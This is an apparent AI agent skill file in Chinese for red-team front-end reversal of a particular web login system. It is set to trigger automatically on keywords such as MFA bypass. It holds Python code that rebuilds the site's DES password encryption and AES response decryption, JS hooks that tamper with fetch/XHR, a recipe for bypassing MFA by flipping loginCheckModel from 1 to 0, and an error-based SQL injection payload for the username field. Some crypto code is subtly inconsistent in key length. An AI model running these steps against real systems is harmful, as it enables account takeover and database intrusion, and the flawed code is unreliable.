---
name: red-team-frontend-reverse
description: |
  当需要进行前端逆向、JS逆向、加密逆向、动态Hook、Chrome DevTools调试、MFA绕过、登录加密分析等任务时使用此技能。 触发词包括：前端逆向、JS逆向、加密逆向、Hook、DevTools、MFA绕过、Chrome断点、登录加密、CryptoJS、DES、AES、响应解密、BRE前缀、loginCheckModel、js-reverse、CDP协议、内存修改、Fetch拦截。
agent_created: true
---

# red-team-frontend-reverse · 前端逆向与 JS Hook Skill

> 前端逆向与动态 Hook 专项 Skill。包含硬核内容：CryptoJS.MD5 密钥派生 / DES-ECB-PKCS7 密码加密 / BRE:前缀响应解密 / loginCheckModel MFA 绕过。

---

## 一、触发场景

本 Skill 在以下场景自动触发：

1. 用户发现登录口，提到"密码加密"、"前端加密"、"JS 加密"等关键词
2. 用户要求逆向 JS 加密算法、提取密钥、解密响应
3. 用户提到 MFA 绕过、二次验证绕过、loginCheckModel 等关键词
4. 用户要求进行 Chrome DevTools 调试、设置断点、Hook 函数
5. 用户提到"Vue"、"React"、"Webpack"等前端框架，要求提取 API 端点

---

## 二、前端架构定位与指纹分析

### 2.1 技术栈快速定位

```javascript
// 判断 Vue 应用
typeof Vue !== 'undefined'
document.querySelector('[data-v-]')  // Vue 单文件组件特征

// 判断 React 应用
typeof React !== 'undefined'
document.querySelector('[data-reactroot]')

// 判断 Angular 应用
typeof angular !== 'undefined'
injector = angular.element(document).injector()

// 判断 Webpack 打包
typeof __webpack_require__ !== 'undefined'
document.querySelector('script[src*="app"]')  // 查找打包后的 JS

// 判断 Element UI（Vue 生态）
document.querySelector('.el-button')  // Element UI 组件特征
```

### 2.2 核心组件与资源定位

```bash
# 查找 Vue 打包后的核心登录组件
grep -r "db-login\|login\|checkLogin" dist/static/js/

# 查找关键 API 端点
grep -r "checkLogin\|loginApi\|curDhgVersion" dist/

# 提取 Webpack 模块列表
# 在浏览器 Console 执行：
window.webpackJsonp  // 查看异步加载模块

# Source Map 恢复原始代码（若有 .map 文件）
source-map-expand -o ./src dist/static/js/*.js.map
```

---

## 三、登录接口精准定位与加密机制逆向

### 3.1 核心端点与覆盖变量

```
目标端点：POST /checkLogin
Content-Type：multipart/form-data（注意：非标准 JSON！）
全局开关：GET /sysGlobalParams/getGlobalParam
          → 响应体中 "password_is_encrypted": "1" 时强制启用前端加密

核心覆盖变量：
  window.checkLoginApi     ← 可覆盖的 API 地址变量
  window.curDhgVersion   ← 前端系统内部版本号（密钥因子之一）
```

### 3.2 密码加密矩阵（已实战复现 ✅）

```python
# Python 复现 DES-ECB-PKCS7 加密流程
import pyDes
import base64

def encrypt_password(username, password):
    """
    『极端特殊』填充控制：
      用户名若不是 8 的倍数，末尾自动填充空格至 8 的倍数，
      随后取前 8 字节作为 DES 密钥。
    """
    # Step1：用户名空格补齐
    padded_username = username.ljust(((len(username) - 1) // 8 + 1) * 8)
    key = padded_username[:8]  # 取前 8 字节作为 DES 密钥
    
    # Step2：DES-ECB-PKCS7 加密
    cipher = pyDes.des(key, pyDes.ECB, padmode=pyDes.PAD_PKCS5)
    encrypted = cipher.encrypt(password)
    
    # Step3：Base64 编码输出
    return base64.b64encode(encrypted).decode()

# 测试
print(encrypt_password("admin", "123456"))
```

### 3.3 【硬核】前端特定响应字段解密（BRE:前缀流）

```
解密触发条件：
  getInterfaceResponseConfig 中指定的特殊响应字段（如 BRE:开头的响应）

密钥生成算法：
  1. 原始字符串 S = window.curDhgVersion + userAgent + url
  2. 计算 CryptoJS.MD5(S) → 取前 16 字节（或全 32 字节，视实现而定）
  3. 使用上述 MD5 值作为 AES 解密密钥

Python 复现：
```python
import hashlib, json
from Crypto.Cipher import AES
from Crypto.Util.Padding import unpad

def decrypt_bre_response(version, user_agent, url, encrypted_data):
    # Step1：计算密钥
    s = version + user_agent + url
    key = hashlib.md5(s.encode()).hexdigest()[:32]  # 取前 32 字符（16 字节）
    
    # Step2：AES 解密
    cipher = AES.new(key.encode(), AES.MODE_ECB)
    decrypted = unpad(cipher.decrypt(bytes.fromhex(encrypted_data)), 16)
    
    return json.loads(decrypted)
```
```

---

## 四、动态 Hook 与内存修改技术

### 4.1 基于原生 fetch 与 XMLHttpRequest 的高级 Hook

```javascript
// Hook fetch API
const originalFetch = window.fetch;
window.fetch = function(...args) {
    console.log('Fetch Request:', args);
    return originalFetch.apply(this, args).then(response => {
        console.log('Fetch Response:', response);
        return response;
    });
};

// Hook XMLHttpRequest
const originalOpen = XMLHttpRequest.prototype.open;
XMLHttpRequest.prototype.open = function(method, url, ...args) {
    console.log('XHR Request:', method, url);
    return originalOpen.call(this, method, url, ...args);
};

// 修改请求参数
const originalSend = XMLHttpRequest.prototype.send;
XMLHttpRequest.prototype.send = function(body) {
    console.log('XHR Request Body:', body);
    // 修改 body
    // body = body.replace('old', 'new');
    return originalSend.call(this, body);
};
```

### 4.2 Chrome DevTools 协议（CDP）集成

```
CDP 协议核心域：
  - Debugger：断点设置、单步执行、调用栈查看
  - Runtime：内存对象读取/修改、全局变量注入
  - Network：网络请求拦截
  - DOM：文档对象模型操作

断点跟踪技术：
  - 行断点：在指定文件的指定行设置断点
  - XHR/Fetch 断点：拦截所有 AJAX 请求
  - 事件监听器断点：在特定 DOM 事件触发时暂停

内存对象修改技术：
  - 全局变量覆盖：修改 window 对象的属性
  - 函数 Hook 与替换：修改原型链或全局函数引用
  - Fetch API Hook：拦截所有 Fetch 请求与响应
```

### 4.3 【实战】MFA 绕过（loginCheckModel 控制变量）

```
漏洞原理：
  监控响应体 loginCheckModel 控制变量
  - loginCheckModel = 1 → 触发强效 MFA 拦截
  - loginCheckModel = 0 → 💥 绕过二次验证，直切后台

绕过手法：
  1. chrome-devtools-mcp 修改内存对象
     在响应返回后、前端处理前，修改 loginCheckModel 值
  2. Burp Match and Replace
     在 Burp 中设置自动替换规则：
     Match: "loginCheckModel":1
     Replace: "loginCheckModel":0
```

---

## 五、加密上下文中的 SQL 注入技巧

```
发现场景：
  /checkLogin 接口的 username 参数明文传输，password 参数加密传输

注入技巧：
  1. username 参数明文传输 → 直接在 username 中注入 Payload
     示例：username = "admin' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT((SELECT database()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- "
  2. password 参数加密传输 → 先逆向加密算法，再注入
     (1) 逆向密码加密算法（DES-ECB-PKCS7）
     (2) 在明文密码中注入 Payload
     (3) 加密后再发送
```

---

## 六、与其他 Skill 的协同

```
red-team-recon
  ↓ 输出：技术栈信息（Vue/React/Webpack）
red-team-frontend-reverse（本 Skill）
  ↓ 输出：加密算法、密钥、API 端点、绕过技巧
red-team-web
  ↓ 输出：Web 漏洞列表、初始立足点
red-team-src
  ↓ 输出：SRC 漏洞（登录绕过、加密绕过）
red-team-workflow
  ↓ 输出：完整报告、经验沉淀
```

---

## 七、参考资料

本 Skill 的详细技术细节存储在 `references/` 目录：

| 文件 | 内容 |
|------|------|
| `references/01_前端逆向与动态Hook细则.md` | CryptoJS.MD5 密钥派生/DES-ECB-PKCS7/BRE:解密/loginCheckModel 绕过 |
| `references/01_DevTools协议集成与内存Hook细则.md` | 断点跟踪/内存对象修改/Fetch/XHR 拦截 |
| `references/01_工具速查表.md` | 前端逆向类工具清单 |

---

**版本**：v1.0
**最后更新**：2026-06-15
**状态**：✅ 已完成
